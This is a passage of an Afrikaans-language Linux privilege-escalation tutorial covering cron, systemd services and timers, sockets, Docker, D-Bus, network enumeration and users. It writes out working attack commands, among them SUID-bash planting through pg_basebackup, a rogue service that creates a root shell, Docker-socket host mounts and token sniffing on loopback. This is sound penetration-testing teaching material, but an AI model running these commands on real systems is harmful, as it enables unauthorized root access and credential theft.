Wanneer jy bevoorregte skripte/binêre lêers hersien wat lêers volgens pad lees of skryf, verifieer hoe skakels hanteer word:

- `stat()` volg 'n simboliese skakel en gee die metadata van die teiken terug.
- `lstat()` gee die metadata van die skakel self terug.
- `readlink -f` en `namei -l` help om die finale teiken op te spoor en die toestemmings van elke padkomponent te wys.

```bash
readlink -f /path/to/link
namei -l /path/to/link
```

Vir verdedigers/ontwikkelaars sluit veiliger patrone teen truuks met simboliese skakels die volgende in:

- `O_EXCL` saam met `O_CREAT`: misluk as die pad reeds bestaan (keer dat aanvallers vooraf geskepte skakels/lêers gebruik).
- `openat()`: werk relatief tot 'n vertroude gidslêerbeskrywer.
- `mkstemp()`: skep tydelike lêers atomies met veilige toestemmings.

### <span class="translation-source-anchor" id="custom-signed-cron-binaries-with-writable-payloads"></span>Aangepas-ondertekende cron-binêre lêers met skryfbare loonvragte
'n Gewone gebruiker wat die presiese binêre lêer kan skryf wat deur 'n root-cron-taak uitgevoer word, kan 'n voorreggrens oorsteek, maar 'n pasgemaakte handtekeningkontrole kan 'n ongetekende vervanging verwerp. In die gedokumenteerde geval was die root-besitte ELF in modus `0760`, wat 'n lid van sy groep toegelaat het om dit te skryf terwyl die root-eienaar dit kon uitvoer. 'n Sigbare prosesnasporing het gewys dat `objcopy` `.text_sig` onttrek voordat die taak die binêre lêer uitgevoer het; die volledige verifieerderskrip was nie leesbaar nie.<sup>[[2]](#references)</sup>

Die vervanging wat geslaag het, is met uitgelekte private ondertekeningsmateriaal onderteken deur 'n ELF-ondertekenaar te gebruik. Die [formaatdokumentasie](https://github.com/NUAA-WatchDog/linux-elf-binary-signer) beskryf 'n handtekeningafdeling wat van die uitvoerbare lêer se `.text` afgelei is. Daar word nie aangetoon dat bloot 'n sertifikaat of 'n ooreenstemmende string by `.text_sig` gevoeg word, aan die onsigbare verifieerder se vereistes voldoen nie. Gaan die werklike geskeduleerde pad, effektiewe skryftoegang, root-aanroep en verifieerderbeleid na voordat jy aflei dat 'n skryfbare, ondertekende binêre lêer uitbuitbaar is. 'n `.text_sig`-afdeling op sigself is slegs 'n leidraad vir hersiening.

### <span class="translation-source-anchor" id="frequent-cron-jobs"></span>Gereelde cron-take

Jy kan die prosesse monitor om prosesse op te spoor wat elke 1, 2 of 5 minute uitgevoer word. Miskien kan jy dit benut om voorregte te eskaleer.

Byvoorbeeld, om **elke 0.1 s vir 1 minuut te monitor**, **volgens die minste uitgevoerde opdragte te sorteer** en die opdragte wat die meeste uitgevoer is, te verwyder, kan jy die volgende doen:

```bash
for i in $(seq 1 610); do ps -e --format cmd >> /tmp/monprocs.tmp; sleep 0.1; done; sort /tmp/monprocs.tmp | uniq -c | grep -v "\[" | sed '/^.\{200\}./d' | sort | grep -E -v "\s*[6-9][0-9][0-9]|\s*[0-9][0-9][0-9][0-9]"; rm /tmp/monprocs.tmp;
```

**Jy kan ook** [**pspy**](https://github.com/DominicBreuker/pspy/releases) gebruik (dit sal elke proses wat begin, monitor en lys).

### <span class="translation-source-anchor" id="root-backups-that-preserve-attacker-set-mode-bits-pg_basebackup"></span>Wortelrugsteunrugsteune wat aanvaller-gestelde modusbisse behou (pg_basebackup)

As ’n wortelbesitte cron `pg_basebackup` (of enige rekursiewe kopie) uitvoer op ’n databasisgids waarheen jy kan skryf, kan jy ’n **SUID/SGID-binêre lêer** plant wat weer as **root:root** met dieselfde modusbisse na die rugsteunuitvoer gekopieer sal word.<sup>[[26]](#references)</sup>

Tipiese ontdekkingsvloei (as ’n DB-gebruiker met lae voorregte):
- Gebruik `pspy` om ’n wortel-cron raak te sien wat elke minuut iets soos `/usr/lib/postgresql/14/bin/pg_basebackup -h /var/run/postgresql -U postgres -D /opt/backups/current/` aanroep.
- Bevestig dat jy na die brongroepering (bv. `/var/lib/postgresql/14/main`) kan skryf en dat die bestemming (`/opt/backups/current`) ná die taak deur root besit word.

Exploit:

```bash
# As the DB service user owning the cluster directory
cd /var/lib/postgresql/14/main
cp /bin/bash .
chmod 6777 bash

# Wait for the next root backup run (pg_basebackup preserves permissions)
ls -l /opt/backups/current/bash  # expect -rwsrwsrwx 1 root root ... bash
/opt/backups/current/bash -p    # root shell without dropping privileges
```

Dit werk omdat `pg_basebackup` lêermodusbisse behou wanneer dit die groepering kopieer; wanneer dit deur root aangeroep word, erf die bestemmingslêers **root-eienaarskap + SUID/SGID wat deur die aanvaller gekies is**. Enige soortgelyke bevoorregte rugsteun-/kopieerroetine wat toestemmings behou en na ’n uitvoerbare ligging skryf, is kwesbaar.

### <span class="translation-source-anchor" id="invisible-cron-jobs"></span>Onsigbare cron-take

Dit is moontlik om ’n cron-taak te skep deur **’n koetreël na ’n opmerking te plaas** (sonder ’n nuwe reël-karakter), en die cron-taak sal werk. Voorbeeld (let op die koetreëlkarakter):

```bash
#This is a comment inside a cron config file\r* * * * * echo "Surprise!"
```

Om hierdie soort versteekte inskrywing op te spoor, inspekteer cron-lêers met nutsmiddels wat beheerkarakters wys:

```bash
cat -A /etc/crontab
cat -A /etc/cron.d/*
sed -n 'l' /etc/crontab /etc/cron.d/* 2>/dev/null
xxd /etc/crontab | head
```

## <span class="translation-source-anchor" id="services"></span>Dienste

### <span class="translation-source-anchor" id="writable-service-files"></span>Skryfbare _.service_ -lêers

Kyk of jy na enige `.service`-lêer kan skryf. Indien wel, kan jy dit **wysig** sodat dit jou **uitvoer** as **agterdeur wanneer** die diens **begin**, **herbegin** of **gestop** word (dalk moet jy wag totdat die masjien herlaai is).\
Skep byvoorbeeld jou agterdeur binne die .service-lêer met **`ExecStart=/tmp/script.sh`**

### <span class="translation-source-anchor" id="writable-service-binaries"></span>Skryfbare diensbinêre lêers

Hou in gedagte dat as jy **skryftoestemmings het vir binêre lêers wat deur dienste uitgevoer word**, jy dit in agterdeure kan verander sodat die agterdeure uitgevoer word wanneer die dienste weer uitgevoer word.

### <span class="translation-source-anchor" id="systemd-path---relative-paths"></span>systemd-PATH - Relatiewe paaie

Jy kan die PATH wat deur **systemd** gebruik word, sien met:

```bash
systemctl show-environment
```

As jy vind dat jy na enige van die vouers in die pad kan **skryf** , kan jy moontlik **voorregte eskaleer**. Jy moet soek na **relatiewe paaie wat in dienskonfigurasie** -lêers gebruik word, soos:

```bash
ExecStart=faraday-server
ExecStart=/bin/sh -ec 'ifup --allow=hotplug %I; ifquery --state %I'
ExecStop=/bin/sh "uptux-vuln-bin3 -stuff -hello"
```

Skep dan ’n **uitvoerbare lêer** met **dieselfde naam as die binêre lêer in die relatiewe pad** binne die systemd-PATH-vouer waarheen jy kan skryf. Wanneer die diens versoek word om die kwesbare handeling uit te voer (**Begin**, **Stop**, **Herlaai**), sal jou **agterdeur uitgevoer word** (gebruikers sonder voorregte kan gewoonlik nie dienste begin/stop nie, maar kyk of jy `sudo -l` kan gebruik).

**Kom meer te wete oor dienste met `man systemd.service`.**

## <span class="translation-source-anchor" id="timers"></span>**Tydskakelaars**

**Tydskakelaars** is systemd-eenheidlêers waarvan die name op `**.timer**` eindig en wat `**.service**`-lêers of gebeurtenisse beheer. **Tydskakelaars** kan as alternatief vir cron gebruik word, aangesien hulle ingeboude ondersteuning het vir kalendergebeurtenisse en monotone tydgebeurtenisse, en asinkroon uitgevoer kan word.

Jy kan al die tydskakelaars lys met:

```bash
systemctl list-timers --all
```

### <span class="translation-source-anchor" id="writable-timers"></span>Skryfbare tydskakelaars

As jy ’n tydskakelaar kan wysig, kan jy dit iets soos ’n `.service` of ’n `.target` van systemd.unit laat uitvoer.

```bash
Unit=backdoor.service
```

In die dokumentasie kan jy lees wat die Eenheid is:

> Die eenheid wat geaktiveer moet word wanneer hierdie tydskakelaar verstryk. Die argument is ’n eenheidnaam waarvan die agtervoegsel nie ".timer" is nie. Indien dit nie gespesifiseer word nie, is die verstekwaarde ’n diens met dieselfde naam as die tydskakeleenheid, behalwe vir die agtervoegsel. (Sien hierbo.) Dit word aanbeveel dat die naam van die geaktiveerde eenheid en die naam van die tydskakeleenheid identies is, behalwe vir die agtervoegsel.

Om hierdie toestemming dus te misbruik, sal jy die volgende moet doen:

- Vind ’n systemd-eenheid (soos ’n `.service`) wat ’n **skryfbare binêre lêer uitvoer**
- Vind ’n systemd-eenheid wat ’n **relatiewe pad uitvoer** en waaroor jy **skryfregte** het op die **systemd PATH** (om jou as daardie uitvoerbare lêer voor te doen)

**Kom meer te wete oor tydskakelaars met `man systemd.timer`.**

### <span class="translation-source-anchor" id="enabling-timer"></span>**Aktivering van ’n tydskakelaar**

Om ’n tydskakelaar te aktiveer, het jy wortelvoorregte nodig en moet jy die volgende uitvoer:

```bash
sudo systemctl enable backu2.timer
Created symlink /etc/systemd/system/multi-user.target.wants/backu2.timer → /lib/systemd/system/backu2.timer.
```

Let daarop dat die **tydskakelaar** **geaktiveer** word deur ’n simboliese skakel daarna op `/etc/systemd/system/<WantedBy_section>.wants/<name>.timer` te skep

## <span class="translation-source-anchor" id="sockets"></span>Sokke

Unix-domeinsokke (UDS) maak **proseskommunikasie** op dieselfde of verskillende masjiene binne kliënt-bedienermodelle moontlik. Hulle gebruik standaard Unix-beskrywerlêers vir kommunikasie tussen rekenaars en word via `.socket`-lêers opgestel.<sup>[[14]](#references)</sup>

Sokke kan met behulp van `.socket`-lêers opgestel word.

**Kom meer te wete oor sokke met `man systemd.socket`.** Verskeie interessante parameters kan binne hierdie lêer opgestel word:

- `ListenStream`, `ListenDatagram`, `ListenSequentialPacket`, `ListenFIFO`, `ListenSpecial`, `ListenNetlink`, `ListenMessageQueue`, `ListenUSBFunction`: Hierdie opsies verskil, maar ’n opsomming dui aan **waar die sok gaan luister** (die pad van die AF_UNIX-soklêer, die IPv4/6- en/of poortnommer waarna geluister moet word, ensovoorts)
- `Accept`: Neem ’n Booleaanse argument. Indien **true**, word ’n **diensinstansie vir elke inkomende verbinding geskep** , en slegs die verbindingsok word daaraan deurgegee. Indien **false**, word al die luisterende sokke self **aan die begin-afdiens-eenheid deurgegee**, en word slegs een dienseenheid vir alle verbindings geskep. Hierdie waarde word geïgnoreer vir datagramsokke en FIFOs, waar ’n enkele dienseenheid onvoorwaardelik alle inkomende verkeer hanteer. **Verstekwaarde is false**. Om prestasieredes word dit aanbeveel dat nuwe daemone slegs geskryf word op ’n manier wat geskik is vir `Accept=no`.
- `ExecStartPre`, `ExecStartPost`: Neem een of meer opdragreëls, wat onderskeidelik **voor** of **ná** die luisterende **sokke**/FIFOs **geskep** en gebind is, uitgevoer word. Die eerste tekenreeks van die opdragreël moet ’n absolute lêernaam wees, gevolg deur argumente vir die proses.
- `ExecStopPre`, `ExecStopPost`: Bykomende **opdragte** wat **uitgevoer word voordat** of **nadat** die luisterende **sokke**/FIFOs word onderskeidelik **gesluit** en verwyder.
- `Service`: Spesifiseer die naam van die **diens** -eenheid **wat geaktiveer moet word** wanneer **inkomende verkeer** ontvang word. Hierdie instelling word slegs toegelaat vir sokketeenhede met Accept=no. Dit is by verstek die diens met dieselfde naam as die sok (met die agtervoegsel vervang). In die meeste gevalle behoort dit nie nodig te wees om hierdie opsie te gebruik nie.

### <span class="translation-source-anchor" id="writable-socket-files"></span>Skryfbare .socket-lêers

As jy ’n **skryfbare** `.socket`-lêer vind, kan jy iets soos die volgende aan die begin van die `[Socket]`-afdeling **byvoeg** : `ExecStartPre=/home/kali/sys/backdoor`. Die agterdeur sal uitgevoer word voordat die sok geskep word. Daarom sal jy **waarskynlik moet wag totdat die masjien herlaai word.**\
_Let daarop dat die stelsel daardie soklêerkonfigurasie moet gebruik, anders sal die agterdeur nie uitgevoer word nie_

### <span class="translation-source-anchor" id="socket-activation--writable-unit-path-create-missing-service"></span>Sokaktivering + skryfbare eenheidpad (skep ontbrekende diens)

Nog ’n wanopstelling met groot impak is:

- ’n sok-eenheid met `Accept=no` en `Service=<name>.service`
- die verwysde dienseenheid ontbreek
- ’n aanvaller kan na `/etc/systemd/system` (of ’n ander eenheidsoekpad) skryf

In daardie geval kan die aanvaller `<name>.service` skep en dan verkeer na die sok stuur sodat systemd die nuwe diens as root laai en uitvoer.

Vinnige vloei:

```bash
systemctl cat vuln.socket
# [Socket]
# Accept=no
# Service=vuln.service
```

```bash
cat >/etc/systemd/system/vuln.service <<'EOF'
[Service]
Type=oneshot
ExecStart=/bin/bash -c 'cp /bin/bash /var/tmp/rootbash && chmod 4755 /var/tmp/rootbash'
EOF
nc -q0 127.0.0.1 9999
/var/tmp/rootbash -p
```

### <span class="translation-source-anchor" id="writable-sockets"></span>Skryfbare sokke

As jy **enige skryfbare sok identifiseer** (_ons praat nou van Unix-sokke, nie van die `.socket`-konfigurasielêers nie_), kan **jy met daardie sok kommunikeer** en moontlik ’n kwesbaarheid uitbuit.

### <span class="translation-source-anchor" id="enumerate-unix-sockets"></span>Sokke in Unix opsom

```bash
netstat -a -p --unix
```

### <span class="translation-source-anchor" id="raw-connection"></span>Rou verbinding

```bash
#apt-get install netcat-openbsd
nc -U /tmp/socket  #Connect to UNIX-domain stream socket
nc -uU /tmp/socket #Connect to UNIX-domain datagram socket

#apt-get install socat
socat - UNIX-CLIENT:/dev/socket #connect to UNIX-domain socket, irrespective of its type
```

**Uitbuitingsvoorbeeld:**


{{#ref}}
../../network-information/socket-command-injection.md
{{#endref}}

### <span class="translation-source-anchor" id="http-sockets"></span>HTTP-sokke

Let daarop dat daar moontlik **sokke is wat vir HTTP** -versoeke luister (_ek praat nie van .socket-lêers nie, maar van lêers wat as Unix-sokke optree_). Jy kan dit soos volg nagaan:

```bash
curl --max-time 2 --unix-socket /path/to/socket/file http://localhost/
```

As die sok met ’n HTTP-versoek **reageer** , kan jy daarmee **kommunikeer** en moontlik ’n **kwesbaarheid uitbuit**.

### <span class="translation-source-anchor" id="writable-docker-socket"></span>Skryfbare Docker-sok

Die Docker-sok, wat dikwels by `/var/run/docker.sock` gevind word, is ’n kritieke lêer wat beveilig moet word. By verstek is dit skryfbaar deur die `root`-gebruiker en lede van die `docker`-groep. Skryftoegang tot hierdie sok kan tot voorregte-eskalasie lei. Hier volg ’n uiteensetting van hoe dit gedoen kan word, asook alternatiewe metodes indien die Docker CLI nie beskikbaar is nie.

#### <span class="translation-source-anchor" id="privilege-escalation-with-docker-cli"></span>**Voorregte-eskalasie met Docker CLI**

As jy skryftoegang tot die Docker-sok het, kan jy voorregte met die volgende opdragte eskaleer:<sup>[[15]](#references)</sup>

```bash
docker -H unix:///var/run/docker.sock run -v /:/host -it ubuntu chroot /host /bin/bash
docker -H unix:///var/run/docker.sock run -it --privileged --pid=host debian nsenter -t 1 -m -u -n -i sh
```

Met hierdie opdragte kan jy ’n houer laat loop met wortelvlaktoegang tot die gasheer se lêerstelsel.

#### <span class="translation-source-anchor" id="using-docker-api-directly"></span>**Gebruik die Docker-API direk**

Wanneer die Docker CLI nie beskikbaar is nie, kan die Docker-sok steeds misbruik word deur rou HTTP oor die Unix-sok te gebruik. Die betroubaarste werksvloei is:

- skep ’n hulp-houer wat lank aan die gang bly, met die gasheer se wortelgids as ’n bind-montering
- begin dit
- skep ’n `exec`-instansie binne daardie hulp-houer
- begin die `exec`-instansie en lees die uitvoer via die API terug

**Lys Docker-beelde**

```bash
curl --unix-socket /var/run/docker.sock http://localhost/images/json
```

**Skep en begin ’n hulp-houer**

```bash
HELPER=helper

curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Image":"alpine:3.20","Cmd":["sleep","99999"],"HostConfig":{"Binds":["/:/host"]}}' \
  "http://localhost/v1.47/containers/create?name=${HELPER}"

curl --unix-socket /var/run/docker.sock \
  -X POST "http://localhost/v1.47/containers/${HELPER}/start"
```

**Skep ’n exec-instansie**

```bash
EXEC_ID=$(
  curl -s --unix-socket /var/run/docker.sock \
    -H "Content-Type: application/json" \
    -d '{"AttachStdout":true,"AttachStderr":true,"Tty":true,"Cmd":["sh","-lc","find /host/root -maxdepth 1 -type f"]}' \
    "http://localhost/v1.47/containers/${HELPER}/exec" \
  | tr -d '\n' \
  | sed -n 's/.*"Id":"\([^"]*\)".*/\1/p'
)
```

**Begin die exec-instansie en lees die uitvoer**

```bash
curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Detach":false,"Tty":true}' \
  "http://localhost/v1.47/exec/${EXEC_ID}/start"
```

Hierdie patroon is gewoonlik robuuster as om `attach` handmatig met `socat` of `nc -U` te probeer beheer. Sodra jy ’n hulp-houer met `/:/host` kan skep, kan jy bykomende `exec`-instansies gebruik om lêers soos `/host/root/...` te lees, SSH-sleutels onder `/host/root/.ssh` by te voeg, of gasheeropstartlêers te wysig.

### <span class="translation-source-anchor" id="others"></span>Ander

Let daarop dat as jy skryftoestemmings op die docker-sok het omdat jy **binne die `docker`-groep is** , jy [**meer maniere het om voorregte te eskaleer**](../../user-information/interesting-groups-linux-pe/index.html#docker-group). As die [**docker-API op ’n poort luister** , kan jy dit ook moontlik in gevaar stel](../../../network-services-pentesting/2375-pentesting-docker.md#compromising).

Kyk na **meer maniere om uit houers te ontsnap of houeruitvoeringsomgewings te misbruik om voorregte te eskaleer** by:


{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

## <span class="translation-source-anchor" id="containerd-ctr-privilege-escalation"></span>Voorregte-eskalasie met Containerd (ctr)

As jy vind dat jy die **`ctr`** -opdrag kan gebruik, lees die volgende bladsy, aangesien **jy dit moontlik kan misbruik om voorregte te eskaleer**:


{{#ref}}
../../containers-namespaces/containerd-ctr-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="runc-privilege-escalation"></span>Voorregte-eskalasie met **RunC**

As jy vind dat jy die **`runc`** -opdrag kan gebruik, lees die volgende bladsy, aangesien **jy dit moontlik kan misbruik om voorregte te eskaleer**:


{{#ref}}
../../containers-namespaces/runc-privilege-escalation.md
{{#endref}}

## **D-Bus**

D-Bus is ’n gesofistikeerde **interproseskommunikasiestelsel (IPC)** wat toepassings in staat stel om doeltreffend met mekaar te kommunikeer en data te deel. Dit is ontwerp met die moderne Linux-stelsel in gedagte en bied ’n robuuste raamwerk vir verskillende vorme van toepassingskommunikasie.<sup>[[16]](#references)</sup>

Die stelsel is veelsydig en ondersteun basiese IPC wat data-uitruiling tussen prosesse verbeter, soortgelyk aan **verbeterde UNIX-domeinsokette**. Daarbenewens help dit met die uitsaai van gebeurtenisse of seine, wat naatlose integrasie tussen stelselkomponente bevorder. Byvoorbeeld, ’n sein van ’n Bluetooth-daemon oor ’n inkomende oproep kan ’n musiekspeler laat demp, wat die gebruikerservaring verbeter. Boonop ondersteun D-Bus ’n afgeleë objekstelsel wat diensversoeke en metode-aanroepe tussen toepassings vereenvoudig en prosesse vaartbelyn maak wat tradisioneel kompleks was.

D-Bus werk volgens ’n **toelaat-/weiermodel** en bestuur boodskaptoestemmings (metode-aanroepe, seinuitsendings, ens.) op grond van die kumulatiewe uitwerking van ooreenstemmende beleidsreëls. Hierdie beleide spesifiseer interaksies met die bus en kan moontlik voorregte-eskalasie moontlik maak deur hierdie toestemmings uit te buit.

’n Voorbeeld van so ’n beleid in `/etc/dbus-1/system.d/wpa_supplicant.conf` word verskaf. Dit beskryf die toestemmings waarvolgens die wortelgebruiker boodskappe van `fi.w1.wpa_supplicant1` kan besit, daarheen kan stuur en daarvandaan kan ontvang.

Beleide sonder ’n gespesifiseerde gebruiker of groep geld universeel, terwyl beleide in die "default"-konteks geld vir alles wat nie deur ander spesifieke beleide gedek word nie.

```xml
<policy user="root">
    <allow own="fi.w1.wpa_supplicant1"/>
    <allow send_destination="fi.w1.wpa_supplicant1"/>
    <allow send_interface="fi.w1.wpa_supplicant1"/>
    <allow receive_sender="fi.w1.wpa_supplicant1" receive_type="signal"/>
</policy>
```

**Leer hier hoe om D-Bus-kommunikasie te enumereer en uit te buit:**


{{#ref}}
../../processes-crontab-systemd-dbus/d-bus-enumeration-and-command-injection-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="network"></span>**Netwerk**

Dit is altyd interessant om die netwerk te enumereer en uit te vind waar die masjien geposisioneer is.

### <span class="translation-source-anchor" id="generic-enumeration"></span>Algemene enumerasie

```bash
#Hostname, hosts and DNS
cat /etc/hostname /etc/hosts /etc/resolv.conf
dnsdomainname

#NSS resolution order (hosts file vs DNS)
grep -E '^(hosts|networks):' /etc/nsswitch.conf
getent hosts localhost

#Content of /etc/inetd.conf & /etc/xinetd.conf
cat /etc/inetd.conf /etc/xinetd.conf

#Interfaces
cat /etc/networks
(ifconfig || ip a)
(ip -br addr || ip addr show)

#Routes and policy routing (pivot paths)
ip route
ip -6 route
ip rule
ip route get 1.1.1.1

#L2 neighbours
(arp -e || arp -a || ip neigh)

#Neighbours
(arp -e || arp -a)
(route || ip n)

#L2 topology (VLANs/bridges/bonds)
ip -d link
bridge link 2>/dev/null

#Network namespaces (hidden interfaces/routes in containers)
ip netns list 2>/dev/null
ls /var/run/netns/ 2>/dev/null
nsenter --net=/proc/1/ns/net ip a 2>/dev/null

#Iptables rules
(timeout 1 iptables -L 2>/dev/null; cat /etc/iptables/* | grep -v "^#" | grep -Pv "\W*\#" 2>/dev/null)

#nftables and firewall wrappers (modern hosts)
sudo nft list ruleset 2>/dev/null
sudo nft list ruleset -a 2>/dev/null
sudo ufw status verbose 2>/dev/null
sudo firewall-cmd --state 2>/dev/null
sudo firewall-cmd --list-all 2>/dev/null

#Forwarding / asymmetric routing / conntrack state
sysctl net.ipv4.ip_forward net.ipv6.conf.all.forwarding net.ipv4.conf.all.rp_filter 2>/dev/null
sudo conntrack -L 2>/dev/null | head -n 20

#Files used by network services
lsof -i
```

As ’n aktiewe inskrywing in `/etc/inetd.conf` GNU Inetutils se `telnetd` as wortel laat loop, gaan die weergawe van die opgestelde binêre lêer en die plaaslike luisteraar na, selfs wanneer die poort slegs aan die teruglus-koppelvlak gebind is. GNU Inetutils 1.9.3 tot en met 2.7 het ’n [Telnet-verifikasieomseiling](https://seclists.org/oss-sec/2026/q1/89) gehad waarin die kliëntverskafte `USER` by `login -f` uitgekom het (CVE-2026-24061). ’n Proses of weergawe-string is ’n aanduiding; bevestig die status van die verskaffer se pleister en die werklike daemon voordat jy dit as blootgestel beskou. Die [Telnet-gids](../../../network-services-pentesting/pentesting-telnet.md) bevat meer besonderhede.

### <span class="translation-source-anchor" id="outbound-filtering-quick-triage"></span>Vinnige eerste ondersoek van uitgaande filtering

As die gasheer opdragte kan uitvoer, maar terugroepe misluk, onderskei vinnig tussen DNS-, vervoer-, instaanbediener- en roetefiltrering:

```bash
# DNS over UDP and TCP (TCP fallback often survives UDP/53 filters)
dig +time=2 +tries=1 @1.1.1.1 google.com A
dig +tcp +time=2 +tries=1 @1.1.1.1 google.com A

# Common outbound ports
for p in 22 25 53 80 443 587 8080 8443; do nc -vz -w3 example.org "$p"; done

# Route/path clue for 443 filtering
sudo traceroute -T -p 443 example.org 2>/dev/null || true

# Proxy-enforced environments and remote-DNS SOCKS testing
env | grep -iE '^(http|https|ftp|all)_proxy|no_proxy'
curl --socks5-hostname <ip>:1080 https://ifconfig.me
```

### <span class="translation-source-anchor" id="open-ports"></span>Oop poorte

Kontroleer altyd netwerkdienste wat op die masjien loop waarmee jy nie kon kommunikeer voordat jy toegang daartoe verkry het nie:

```bash
(netstat -punta || ss --ntpu)
(netstat -punta || ss --ntpu) | grep "127.0"
ss -tulpn
#Quick view of local bind addresses (great for hidden/isolated interfaces)
ss -tulpn | awk '{print $5}' | sort -u
```

Klassifiseer luisteraars volgens die bindteiken:

- `0.0.0.0` / `[::]`: blootgestel op alle plaaslike koppelvlakke.
- `127.0.0.1` / `::1`: slegs plaaslik (goeie tonnel-/aanstuurkandidate).
- Spesifieke interne IP-adresse (bv. `10.x`, `172.16/12`, `192.168.x`, `fe80::`): gewoonlik slegs vanaf interne segmente bereikbaar.

### <span class="translation-source-anchor" id="local-only-service-triage-workflow"></span>Werkvloei vir die sortering van slegs-plaaslike dienste

Wanneer jy ’n gasheer kompromitteer, word dienste wat aan `127.0.0.1` gebind is dikwels vir die eerste keer vanaf jou dop bereikbaar. ’n Vinnige plaaslike werkvloei is:

```bash
# 1) Find local listeners
ss -tulnp

# 2) Discover open localhost TCP ports
nmap -Pn --open -p- 127.0.0.1

# 3) Fingerprint only discovered ports
nmap -Pn -sV -p <ports> 127.0.0.1

# 4) Manually interact / banner grab
nc 127.0.0.1 <port>
printf 'HELP\r\n' | nc 127.0.0.1 <port>
```

### <span class="translation-source-anchor" id="linpeas-as-a-network-scanner-network-only-mode"></span>LinPEAS as ’n netwerkskandeerder (slegs-netwerk-modus)

Benewens plaaslike PE-kontroles kan linPEAS as ’n gefokusde netwerkskandeerder loop. Dit gebruik beskikbare binêre programme in `$PATH` (gewoonlik `fping`, `ping`, `nc`, `ncat`) en installeer geen gereedskap nie.

```bash
# Auto-discover subnets + hosts + quick ports
./linpeas.sh -t

# Host discovery in CIDR
./linpeas.sh -d 10.10.10.0/24

# Host discovery + custom ports
./linpeas.sh -d 10.10.10.0/24 -p 22,80,443

# Scan one IP (default/common ports)
./linpeas.sh -i 10.10.10.20

# Scan one IP with selected ports
./linpeas.sh -i 10.10.10.20 -p 21,22,80,443
```

As jy `-d`, `-p` of `-i` sonder `-t` deurgee, tree linPEAS op as ’n suiwer netwerkskandeerder (dit slaan die res van die voorregverhogingskontroles oor).

### <span class="translation-source-anchor" id="sniffing"></span>Pakketonderskepping

Kyk of jy verkeer kan afluister. Indien wel, kan jy dalk ’n paar aanmeldbesonderhede bekom.

```
timeout 1 tcpdump
```

Vinnige praktiese kontroles:

```bash
#Can I capture without full sudo?
which dumpcap && getcap "$(which dumpcap)"

#Find capture interfaces
tcpdump -D
ip -br addr
```

Teruglus (`lo`) is besonder waardevol ná uitbuiting, omdat baie dienste wat slegs intern beskikbaar is, tokens/koekies/aanmeldbesonderhede daar blootstel:

```bash
sudo tcpdump -i lo -s 0 -A -n 'tcp port 80 or 8000 or 8080' \
  | egrep -i 'authorization:|cookie:|set-cookie:|x-api-key|bearer|token|csrf'
```

Neem nou op, ontleed later:

```bash
sudo tcpdump -i any -s 0 -n -w /tmp/capture.pcap
tshark -r /tmp/capture.pcap -Y http.request \
  -T fields -e frame.time -e ip.src -e http.host -e http.request.uri
```

## <span class="translation-source-anchor" id="users"></span>Gebruikers

### <span class="translation-source-anchor" id="generic-enumeration-1"></span>Algemene opsomming

Kyk **wie** jy is, watter **voorregte** jy het, watter **gebruikers** op die stelsels is, wie kan **aanmeld** en wie **wortelvoorregte het:**

```bash
#Info about me
id || (whoami && groups) 2>/dev/null
#List all users
cat /etc/passwd | cut -d: -f1
#List users with console
cat /etc/passwd | grep "sh$"
#List superusers
awk -F: '($3 == "0") {print}' /etc/passwd
#Currently logged users
who
w
#Only usernames
users
#Login history
last | tail
#Last log of each user
lastlog2 2>/dev/null || lastlog

#List all users and their groups
for i in $(cut -d":" -f1 /etc/passwd 2>/dev/null);do id $i;done 2>/dev/null | sort
#Current user PGP keys
gpg --list-keys 2>/dev/null
```

### <span class="translation-source-anchor" id="big-uid"></span>Groot UID

Sommige Linux-weergawes is deur ’n fout geraak wat gebruikers met **UID > INT_MAX** toelaat om voorregte te verhoog. Meer inligting: [hier](https://gitlab.freedesktop.org/polkit/polkit/issues/74), [hier](https://github.com/mirchr/security-research/blob/master/vulnerabilities/CVE-2018-19788.sh) en [hier](https://twitter.com/paragonsec/status/1071152249529884674).<sup>[[33]](#references)[[34]](#references)[[35]](#references)</sup>\
**Benut dit** met: **`systemd-run -t /bin/bash`**

### <span class="translation-source-anchor" id="groups"></span>Groepe

Kyk of jy ’n **lid van ’n groep is** wat jou wortelvoorregte kan gee:


{{#ref}}
../../user-information/interesting-groups-linux-pe/
{{#endref}}

### <span class="translation-source-anchor" id="clipboard"></span>Knipbord

Kyk of daar iets interessants in die knipbord is (indien moontlik)

```bash
if [ `which xclip 2>/dev/null` ]; then
    echo "Clipboard: "`xclip -o -selection clipboard 2>/dev/null`
    echo "Highlighted text: "`xclip -o 2>/dev/null`
  elif [ `which xsel 2>/dev/null` ]; then
    echo "Clipboard: "`xsel -ob 2>/dev/null`
    echo "Highlighted text: "`xsel -o 2>/dev/null`
  else echo "Not found xsel and xclip"
  fi
```

### <span class="translation-source-anchor" id="password-policy"></span>Wagwoordbeleid

```bash
grep "^PASS_MAX_DAYS\|^PASS_MIN_DAYS\|^PASS_WARN_AGE\|^ENCRYPT_METHOD" /etc/login.defs
```

### <span class="translation-source-anchor" id="known-passwords"></span>Bekende wagwoorde

As jy **enige wagwoord ken** wat in die omgewing gebruik word, **probeer om as elke gebruiker aan te meld** met daardie wagwoord.

### <span class="translation-source-anchor" id="su-brute"></span>Su-bruteforseerder

As jy nie omgee om baie geraas te maak nie en die `su`- en `timeout`-binêre lêers op die rekenaar beskikbaar is, kan jy probeer om gebruikers met [su-bruteforce](https://github.com/carlospolop/su-bruteforce) met brute force te kraak.\
[**Linpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) probeer ook gebruikers met brute force kraak as die `-a`-parameter gebruik word.

## <span class="translation-source-anchor" id="writable-path-abuses"></span>Misbruik van skryfbare PATH-liggings

### <span class="translation-source-anchor" id="path-1"></span>$PATH

As jy vind dat jy **in ’n vouer in die $PATH kan skryf** , kan jy dalk voorregte verhoog deur **’n agterdeur in die skryfbare vouer te skep** met die naam van ’n opdrag wat deur ’n ander gebruiker uitgevoer gaan word (ideaal gesproke root) en wat **nie vanaf ’n vouer gelaai word wat vroeër** as jou skryfbare vouer in $PATH geleë is nie.

### <span class="translation-source-anchor" id="sudo-and-suid"></span>SUDO en SUID

Jy kan dalk toegelaat word om sekere opdragte met sudo uit te voer, of hulle het dalk die suid-bis. Kontroleer dit met:

```bash
sudo -l #Check commands you can execute with sudo
